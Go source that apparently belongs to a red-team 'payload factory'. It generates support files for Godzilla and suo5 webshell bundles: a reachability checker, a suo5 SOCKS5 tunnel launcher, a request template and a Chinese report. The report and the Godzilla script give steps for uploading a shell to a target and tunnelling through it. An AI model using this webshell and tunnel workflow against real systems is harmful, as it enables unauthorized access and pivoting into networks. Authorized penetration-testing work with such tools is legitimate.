package payloadfactory

import (
	"encoding/json"
	"fmt"
	"strings"
)

// buildVerifyScript returns the self-written stdlib-only HTTP reachability
// checker. It performs a plain GET and reports status, length and headers only;
// it never claims protocol validity. The default target is embedded from the
// validated target_url (or left empty so the operator must pass --url / edit
// client-config.json).
func buildVerifyScript(targetURL string) string {
	defaultTarget := `""`
	if targetURL != "" {
		if raw, err := json.Marshal(targetURL); err == nil {
			defaultTarget = string(raw)
		}
	}
	return strings.ReplaceAll(verifyScriptTemplate, "__DEFAULT_TARGET__", defaultTarget)
}

const verifyScriptTemplate = `#!/usr/bin/env python3
"""HTTP reachability checker for a payload-factory bundle.

This helper performs one plain HTTP(S) GET request and reports the HTTP status
code, response length and response headers. It does NOT authenticate and does
NOT speak the Godzilla or suo5 protocol, so a 2xx/3xx response only proves that
the URL answered: it does not prove the shell works.

Protocol-level verification must go through the platform session layer
(register_session / webshell_godzilla / tunnel_deploy) or the real client.
"""

import argparse
import json
import os
import sys
import urllib.error
import urllib.request
from pathlib import Path

DEFAULT_TARGET = __DEFAULT_TARGET__
BODY_PREVIEW_LIMIT = 65536


def resolve_url(cli_url):
    if cli_url and cli_url.strip():
        return cli_url.strip()
    env_url = os.environ.get("SHELL_URL", "").strip()
    if env_url:
        return env_url
    if DEFAULT_TARGET:
        return DEFAULT_TARGET
    config_path = Path(__file__).resolve().parent / "client-config.json"
    try:
        config = json.loads(config_path.read_text(encoding="utf-8"))
        configured = str(config.get("target_url") or "").strip()
        if configured:
            return configured
    except (OSError, ValueError):
        pass
    return ""


def check(url, timeout):
    request = urllib.request.Request(
        url,
        method="GET",
        headers={"User-Agent": "ghoul-payload-factory-verify/1"},
    )
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            body = response.read(BODY_PREVIEW_LIMIT)
            length = response.headers.get("Content-Length")
            return {
                "url": url,
                "method": "GET",
                "reachable": True,
                "status": response.status,
                "content_length": int(length) if length and length.isdigit() else None,
                "bytes_read": len(body),
                "headers": {name: value for name, value in response.headers.items()},
                "protocol_validated": False,
                "note": "HTTP GET only; no shell protocol was exercised, so reachability does not prove the shell works.",
            }
    except urllib.error.HTTPError as error:
        try:
            body = error.read(BODY_PREVIEW_LIMIT)
        except OSError:
            body = b""
        headers = error.headers
        length = headers.get("Content-Length") if headers is not None else None
        return {
            "url": url,
            "method": "GET",
            "reachable": True,
            "status": error.code,
            "content_length": int(length) if length and length.isdigit() else None,
            "bytes_read": len(body),
            "headers": {name: value for name, value in headers.items()} if headers is not None else {},
            "protocol_validated": False,
            "note": "HTTP GET only; no shell protocol was exercised, so reachability does not prove the shell works.",
        }
    except Exception as error:  # report any transport failure honestly
        return {
            "url": url,
            "method": "GET",
            "reachable": False,
            "status": None,
            "content_length": None,
            "bytes_read": 0,
            "headers": {},
            "error": "%s: %s" % (type(error).__name__, error),
            "protocol_validated": False,
            "note": "HTTP GET failed; no shell protocol was exercised.",
        }


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Plain HTTP GET reachability check for a payload-factory shell URL (no protocol validation)."
    )
    parser.add_argument("--url", default="", help="shell URL; defaults to SHELL_URL or target_url in client-config.json")
    parser.add_argument("--timeout", type=float, default=10.0, help="request timeout in seconds (default: 10)")
    args = parser.parse_args(argv)
    if args.timeout <= 0 or args.timeout > 120:
        print("timeout must be between 0 and 120 seconds", file=sys.stderr)
        return 2
    url = resolve_url(args.url)
    if not url:
        print("no target URL: pass --url, set SHELL_URL, or set target_url in client-config.json", file=sys.stderr)
        return 2
    if not (url.startswith("http://") or url.startswith("https://")):
        print("target URL must start with http:// or https://", file=sys.stderr)
        return 2
    result = check(url, args.timeout)
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0 if result.get("reachable") else 1


if __name__ == "__main__":
    raise SystemExit(main())
`

// buildSuo5StartTunnelScript returns the self-written helper that reads
// client-config.json and execs the suo5 CLI with --auth; the credential is
// passed to the child only through argv and never printed.
func buildSuo5StartTunnelScript() string {
	return suo5StartTunnelScriptTemplate
}

const suo5StartTunnelScriptTemplate = `#!/usr/bin/env python3
"""Start a local suo5 SOCKS5 tunnel from this bundle client-config.json.

Reads the shell URL, local port and SOCKS5 auth from client-config.json (mode
0600), then execs the suo5 CLI:

    suo5 -t <shell-url> -l 127.0.0.1:<port> --auth <username>:<password>

The auth string is passed to the child process as argv only; this script never
prints it. Point GHOUL_SUO5_PATH (or SUO5_PATH) at the suo5 binary, or make
suo5 available on PATH.
"""

import argparse
import json
import os
import shutil
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
DEFAULT_CONFIG = HERE / "client-config.json"


def load_config(path):
    try:
        with open(path, "r", encoding="utf-8") as handle:
            data = json.load(handle)
    except FileNotFoundError:
        raise SystemExit("client-config.json not found: %s" % path)
    except (OSError, ValueError) as error:
        raise SystemExit("cannot read client-config.json (%s): %s" % (path, error))
    if not isinstance(data, dict):
        raise SystemExit("client-config.json must contain a JSON object")
    return data


def find_binary(config):
    configured = str(config.get("suo5_path") or "").strip()
    if configured:
        return configured
    for name in ("GHOUL_SUO5_PATH", "SUO5_PATH"):
        value = os.environ.get(name, "").strip()
        if value:
            return value
    found = shutil.which("suo5")
    if found:
        return found
    raise SystemExit("suo5 CLI not found; set GHOUL_SUO5_PATH or install suo5 on PATH")


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Start a local suo5 SOCKS5 tunnel using this bundle client-config.json (auth is never printed)."
    )
    parser.add_argument("--target", default="", help="shell URL; overrides target_url from client-config.json")
    parser.add_argument("--port", type=int, default=0, help="local SOCKS5 port; overrides local_port from client-config.json")
    parser.add_argument("--config", default=str(DEFAULT_CONFIG), help="path to client-config.json")
    parser.add_argument("--dry-run", action="store_true", help="print the command with the auth value redacted and exit")
    args = parser.parse_args(argv)

    config = load_config(args.config)
    target = args.target.strip() or str(config.get("target_url") or "").strip()
    if not target:
        raise SystemExit("no shell URL: pass --target or set target_url in client-config.json")
    port = args.port or int(config.get("local_port") or 1111)
    if port < 1024 or port > 65535:
        raise SystemExit("port must be between 1024 and 65535")
    auth = config.get("auth") if isinstance(config.get("auth"), dict) else {}
    username = str(auth.get("username") or "").strip()
    password = str(auth.get("password") or "")
    if not username or not password:
        raise SystemExit("client-config.json is missing auth.username/auth.password")
    for value in (username, password):
        if ":" in value or "\n" in value or "\r" in value:
            raise SystemExit("auth username/password contains characters that are unsafe for --auth")
    try:
        binary = find_binary(config)
    except SystemExit:
        if not args.dry_run:
            raise
        binary = "suo5"
    listen = "127.0.0.1:%d" % port
    print("[start_tunnel] target=%s listen=%s auth=redacted" % (target, listen), flush=True)
    if args.dry_run:
        print("[start_tunnel] dry-run: %s -t %s -l %s --auth <redacted>" % (binary, target, listen))
        return 0
    try:
        os.execv(binary, [binary, "-t", target, "-l", listen, "--auth", "%s:%s" % (username, password)])
    except OSError as error:
        raise SystemExit("failed to start suo5 CLI (%s): %s" % (binary, error))


if __name__ == "__main__":
    raise SystemExit(main())
`

// buildGodzillaStartTunnelScript returns an honest guidance script for Godzilla
// bundles. The official Godzilla protocol is driven by the platform session
// layer, so no standalone tunnel is started here; the script only prints next
// steps and never prints credentials. This is a documented deviation from the
// upstream Python tool, which shelled out to a Python suo5 manager.
func buildGodzillaStartTunnelScript() string {
	return godzillaStartTunnelScriptTemplate
}

const godzillaStartTunnelScriptTemplate = `#!/usr/bin/env python3
"""Next-step guidance for a generated Godzilla bundle.

Godzilla shells speak the official Godzilla protocol, so this bundle starts no
standalone tunnel: protocol access, verification and tunnelling go through the
platform session layer. This helper only prints the next steps and never prints
or transmits credentials.
"""

import argparse
import json
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
DEFAULT_CONFIG = HERE / "client-config.json"


def load_config(path):
    try:
        with open(path, "r", encoding="utf-8") as handle:
            data = json.load(handle)
    except FileNotFoundError:
        raise SystemExit("client-config.json not found: %s" % path)
    except (OSError, ValueError) as error:
        raise SystemExit("cannot read client-config.json (%s): %s" % (path, error))
    if not isinstance(data, dict):
        raise SystemExit("client-config.json must contain a JSON object")
    return data


def main(argv=None):
    parser = argparse.ArgumentParser(
        description="Print manual next steps for a generated Godzilla bundle (no network I/O, no secrets printed)."
    )
    parser.add_argument("--config", default=str(DEFAULT_CONFIG), help="path to client-config.json")
    args = parser.parse_args(argv)
    config = load_config(args.config)
    shell_file = str(config.get("shell_file") or "").strip() or "<shell file>"
    target = str(config.get("target_url") or "").strip() or "<shell-url-after-upload>"
    payload = str(config.get("payload") or "").strip() or "<payload>"
    cryptor = str(config.get("cryptor_friendly") or config.get("cryptor") or "").strip() or "<cryptor>"
    encoding = str(config.get("encoding") or "UTF-8").strip()
    print("[godzilla] no standalone tunnel is started by this bundle.")
    print("[godzilla] shell file : %s" % shell_file)
    print("[godzilla] target URL : %s" % target)
    print("[godzilla] payload    : %s" % payload)
    print("[godzilla] cryptor    : %s" % cryptor)
    print("[godzilla] encoding   : %s" % encoding)
    print("[godzilla] next steps :")
    print("  1. Upload the shell file to the target through a real upload/write channel.")
    print("  2. Verify/register the shell through the platform session layer:")
    print("       webshell_godzilla operation=test, url=%s, password/secret_key from client-config.json, payload=%s, cryptor=%s, encoding=%s" % (target, payload, cryptor, encoding))
    print("       register_session driver=godzilla, url=%s, password/secret_key from client-config.json, payload=%s, cryptor=%s, encoding=%s" % (target, payload, cryptor, encoding))
    print("  3. Use session_exec / session_read / session_write on the registered session,")
    print("     or tunnel_deploy(adapter=suo5) once the session is registered.")
    print("[godzilla] Credentials stay in client-config.json (mode 0600); this script never prints them.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
`

// buildRequestTemplate returns request.http: a parameterized reference template
// with @TARGET_URL@/@PASSWORD@/@SECRET_KEY@ placeholders. It is deliberately not
// an upload package and not a ready-to-send authenticated request.
func buildRequestTemplate(p bundlePlan) string {
	var b strings.Builder
	b.WriteString("# request.http - parameterized reference template for this payload-factory bundle.\n")
	b.WriteString("#\n")
	b.WriteString("# This is NOT an upload package and NOT a ready-to-send authenticated shell request.\n")
	b.WriteString("# Upload the shell file (`" + p.outputName + "`) through the target real upload/write\n")
	b.WriteString("# path first, then record the actual URL. This file only shows where placeholders\n")
	b.WriteString("# go; it does not perform uploads, authentication or protocol traffic.\n")
	b.WriteString("#\n")
	b.WriteString("# Placeholders (fill from client-config.json, mode 0600; never commit or share it):\n")
	b.WriteString("#   @TARGET_URL@   full URL of the uploaded shell\n")
	b.WriteString("#   @PASSWORD@     shell credential / request parameter name\n")
	b.WriteString("#   @SECRET_KEY@   shell communication secret\n")
	b.WriteString("#\n")
	b.WriteString("# Bundle: family=" + p.family + " container=" + p.container + " payload=" + p.payload + " cryptor=" + p.cryptor + " encoding=" + p.encoding + "\n")
	if p.family == FamilySuo5 {
		b.WriteString("# For suo5, tunnel traffic is produced by start_tunnel.py / the suo5 client; @PASSWORD@\n")
		b.WriteString("# maps to the local SOCKS5 auth password in client-config.json and @SECRET_KEY@ is\n")
		b.WriteString("# unused (kept only for a uniform placeholder set).\n")
	} else {
		b.WriteString("# For Godzilla, request bodies are produced by the official protocol bridge\n")
		b.WriteString("# (webshell_godzilla / register_session driver=godzilla); do not hand-craft them.\n")
	}
	b.WriteString("#\n")
	b.WriteString("# Example reachability request (replace @TARGET_URL@ first; it only checks that the\n")
	b.WriteString("# URL answers and is not a protocol test):\n")
	b.WriteString("GET @TARGET_URL@ HTTP/1.1\n")
	b.WriteString("Host: <target-host>\n")
	b.WriteString("User-Agent: payload-factory-reference/1\n")
	b.WriteString("Accept: */*\n")
	b.WriteString("Connection: close\n")
	return b.String()
}

type reportInput struct {
	plan               bundlePlan
	artifactID         string
	shellSHA256        string
	shellBytes         int64
	createdAt          string
	plaintextRequested bool
}

// buildReport renders the Chinese report.md. It never includes plaintext
// credentials and states explicitly that nothing has been verified or connected.
func buildReport(in reportInput) string {
	p := in.plan
	var b strings.Builder
	w := func(format string, args ...any) { fmt.Fprintf(&b, format+"\n", args...) }

	w("# Payload Factory 交付物报告（%s / %s）", p.family, p.container)
	w("")
	w("## 验证状态（重要）")
	w("")
	w("**未验证 / 未连接真实目标。**")
	w("")
	w("本交付物仅在本地生成，尚未上传到任何目标、未连接真实目标、未执行协议层验证；不伪造任何结果或证据，也不包含任何实测结果。")
	w("下文所有步骤均为待执行的操作说明；实际结果需人工上传并实测后另行记录。")
	w("")
	w("## 生成信息")
	w("")
	w("| 项目 | 值 |")
	w("| --- | --- |")
	w("| artifact_id | `%s` |", in.artifactID)
	w("| family | %s |", p.family)
	w("| container | %s |", p.container)
	w("| payload | %s |", orDash(p.payload))
	w("| cryptor | %s |", orDash(p.cryptor))
	w("| encoding | %s |", orDash(p.encoding))
	if p.targetURL != "" {
		w("| target_url | `%s` |", p.targetURL)
	} else {
		w("| target_url | 未提供（上传后填写实际 URL） |")
	}
	w("| created_at (UTC) | %s |", in.createdAt)
	w("| Shell 文件 | `%s` |", p.outputName)
	w("| Shell SHA-256 | `%s` |", in.shellSHA256)
	w("| Shell 字节数 | %d |", in.shellBytes)
	if p.family == FamilySuo5 && p.suo5 != nil {
		w("| 模板来源 | zema1/suo5 %s（commit `%s`，%s） |", Suo5SourceVersion, Suo5SourceCommit, Suo5SourceLicense)
		w("| 模板文件 | `%s`（SHA-256 `%s`，%d 字节） |", p.suo5.Template, p.suo5.TemplateSHA256, p.suo5.TemplateBytes)
		w("| 本地 SOCKS5 端口 | `127.0.0.1:%d` |", p.localPort)
	}
	if p.family == FamilyGodzilla && p.godzilla != nil {
		genVersion := orDash(p.godzilla.Version)
		if p.godzilla.Version != "" && p.godzilla.Version != GodzillaVersion {
			w("| Godzilla 生成器 | gsl5.jar 发行版 `%s`（生成器报告版本 `%s`；SHA-256 `%s`） |", GodzillaVersion, genVersion, orDash(p.godzilla.JARSHA256))
		} else {
			w("| Godzilla 生成器 | gsl5.jar `%s`（SHA-256 `%s`） |", genVersion, orDash(p.godzilla.JARSHA256))
		}
	}
	w("")
	w("## 生成文件")
	w("")
	w("| 文件 | 说明 |")
	w("| --- | --- |")
	w("| `%s` | 生成的 Shell 文件；需通过目标真实上传/写入通道投放，并记录实际访问 URL。 |", p.outputName)
	w("| `%s` | 服务端/操作者侧配置（权限 0600），包含实际凭据；不登记为共享 artifact、不随报告分发；默认不通过工具结果返回明文。 |", ClientConfigFile)
	w("| `%s` | 自写 HTTP 可达性检查脚本：仅发起普通 GET，输出状态码/响应长度/响应头；不校验 Shell 协议，不代表 Shell 可用。 |", VerifyScriptFile)
	if p.family == FamilySuo5 {
		w("| `%s` | 自写 suo5 隧道启动脚本：读取 `%s`，以 `--auth` 启动 suo5 CLI，本地监听 `127.0.0.1:%d`；认证信息不打印到日志。 |", StartTunnelFile, ClientConfigFile, p.localPort)
	} else {
		w("| `%s` | 自写后续步骤提示脚本：Godzilla 协议由平台会话层驱动，本交付物不启动独立隧道；脚本仅打印登记/验证/接入步骤，不联网、不打印凭据。 |", StartTunnelFile)
	}
	w("| `%s` | 参数化参考模板（含 `@TARGET_URL@` / `@PASSWORD@` / `@SECRET_KEY@` 占位符）；不是上传包，也不是可直接发送的认证请求。 |", RequestFile)
	w("| `%s` | 机器可读元数据（来源、版本、哈希、大小、时间等）；不含明文凭据。 |", MetadataFile)
	w("| `%s` | 本报告。 |", ReportFile)
	w("")
	w("## 上传步骤")
	w("")
	w("1. 通过目标上真实可用的文件写入/上传通道，把 Shell 文件上传到可访问目录。")
	w("2. 记录实际访问 URL（不要使用示例地址）。")
	w("3. 不要伪造上传结果；若上传失败，如实记录失败原因。")
	w("4. `%s` 仅为参数化参考模板，不执行上传；请使用目标真实上传入口。", RequestFile)
	w("")
	w("## 验证步骤")
	w("")
	w("> 注意：`%s` 只检查 URL 是否响应（普通 HTTP GET，输出状态码/长度/响应头），不会验证 Godzilla/suo5 协议；2xx/3xx 不能证明 Shell 可用。", VerifyScriptFile)
	w("")
	w("```bash")
	w("python3 %s --url \"<实际 Shell URL>\"", VerifyScriptFile)
	w("```")
	w("")
	if p.family == FamilyGodzilla {
		w("### 协议层验证（Godzilla）")
		w("")
		w("- 使用平台工具 `webshell_godzilla`（operation=test）或 `register_session`（driver=godzilla）登记会话；`url`、`password`、`secret_key`、`payload`、`cryptor`、`encoding` 取自 `%s`（该文件为 0600，默认不通过工具结果返回明文，需操作者在服务端/工作区读取）。", ClientConfigFile)
		w("- 登记成功后，使用 `session_exec` / `session_read` / `session_write` 操作该会话；需要 SOCKS 隧道时使用 `tunnel_deploy`（adapter=suo5）。")
		w("- 上述协议验证尚未执行；结果必须以真实返回为准，不得补写或伪造。")
	} else {
		w("### 协议层验证（suo5）")
		w("")
		w("- 上传后可由平台受管隧道验证：`tunnel_deploy`（adapter=suo5），或在本机运行 `%s` 后通过本地 SOCKS5 代理访问目标验证。", StartTunnelFile)
		w("- 本交付物不包含任何实测结论；验证结果必须以真实返回为准。")
	}
	w("")
	w("## 启动 / 接入步骤")
	w("")
	if p.family == FamilyGodzilla {
		w("Godzilla 会话由平台会话层驱动，本交付物不启动独立隧道进程；`%s` 仅打印后续步骤（不联网、不打印凭据）：", StartTunnelFile)
		w("")
		w("1. 上传 Shell 文件并记录实际 URL。")
		w("2. 用 `webshell_godzilla`（operation=test）或 `register_session`（driver=godzilla）登记会话；字段取自 `%s`。", ClientConfigFile)
		w("3. 登记后使用 `session_exec` / `session_read` / `session_write`；需要 SOCKS 隧道时使用 `tunnel_deploy`（adapter=suo5）。")
		w("")
		w("```bash")
		w("python3 %s", StartTunnelFile)
		w("```")
	} else {
		w("1. 上传 Shell 文件并确认实际 URL。")
		w("2. 在本机执行下列命令（`--target` 可省略；若 `%s` 的 `target_url` 已填写则使用该值）：", ClientConfigFile)
		w("")
		w("```bash")
		w("python3 %s --target \"<实际 Shell URL>\"", StartTunnelFile)
		w("```")
		w("")
		w("3. 脚本读取 `%s`，以 `suo5 -t <Shell URL> -l 127.0.0.1:<port> --auth <user>:<pass>` 启动；认证信息仅经参数传给子进程，不打印到日志。实际端口见 `%s` 与 `%s` 的 `local_port`。", ClientConfigFile, ClientConfigFile, MetadataFile)
		w("4. 通过 `127.0.0.1:<port>` 的带认证 SOCKS5 代理访问目标；使用完毕及时停止进程。")
		w("5. 需要本机已安装 suo5 CLI（可用 `GHOUL_SUO5_PATH` 指定路径）；也可直接用平台 `tunnel_deploy`（adapter=suo5）。")
	}
	w("")
	w("## 来源与许可")
	w("")
	if p.family == FamilyGodzilla {
		w("- Godzilla 家族 Shell 由平台注入的 Godzilla 官方生成器生成，使用 gsl5.jar 发行版 `%s`（SHA-256 `%s`）。", GodzillaVersion, orDash(p.godzilla.JARSHA256))
		w("- 来源：%s（release `%s`）。该仓库未提供项目级开源许可；随包第三方许可见 `packaging/godzilla/licenses`。", GodzillaRepository, GodzillaVersion)
		w("- 平台不复制上游源码；生成结果与哈希记录在 `%s` 的 `source` 字段。", MetadataFile)
	} else {
		w("- suo5 服务端脚本为上游 zema1/suo5 `%s`（commit `%s`，%s 许可）的模板原样拷贝：`%s`（SHA-256 `%s`）。", Suo5SourceVersion, Suo5SourceCommit, Suo5SourceLicense, p.suo5.Template, p.suo5.TemplateSHA256)
		w("- 来源：%s；许可与来源说明见 `packaging/suo5-payloads/LICENSE` 与 `SOURCE.md`，哈希记录在 `%s` 的 `source` 字段。", Suo5Repository, MetadataFile)
	}
	w("")
	w("## 凭据与安全")
	w("")
	w("- 实际凭据只写入本目录的 `%s`（权限 0600）；该文件不登记为共享 artifact、不随报告/元数据分发，也不应提交到仓库。", ClientConfigFile)
	if in.plaintextRequested {
		w("- 本次调用显式开启了明文返回（`include_plaintext_secrets=true` 且服务端允许），凭据仅出现在工具结果的 `secrets` 字段与本目录 `%s` 中；本报告与 `%s` 始终不写入明文凭据。", ClientConfigFile, MetadataFile)
	} else {
		w("- 本次调用未返回明文凭据；`%s` 路径默认不随工具结果返回，`%s` 与本报告均不写入明文凭据。", ClientConfigFile, MetadataFile)
	}
	w("- 上传、验证与隧道使用须在授权范围内进行，并遵守 OPSEC；不得把 Shell 文件或 `%s` 提交到公共仓库。", ClientConfigFile)
	w("")
	w("## 未验证声明")
	w("")
	w("本交付物未执行任何目标侧验证：未上传、未连接真实目标、未运行协议测试、未产生实测证据。`%s` 仅为普通 HTTP GET 可达性检查；协议验证必须通过 `register_session` / `webshell_godzilla` / `tunnel_deploy` 或真实客户端完成。请以真实测试结果为准，禁止伪造或补写未执行的结果。", VerifyScriptFile)
	return b.String()
}

func orDash(v string) string {
	if strings.TrimSpace(v) == "" {
		return "-"
	}
	return v
}
